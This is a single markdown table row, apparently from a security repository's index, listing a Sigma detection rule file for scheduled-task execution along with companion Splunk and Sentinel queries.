| [`agc017-scheduled-task-execution.yml`](detections/agc017-scheduled-task-execution.yml) | Repo `detections/` | Portable Sigma detection rule + Splunk SPL & Sentinel KQL queries |
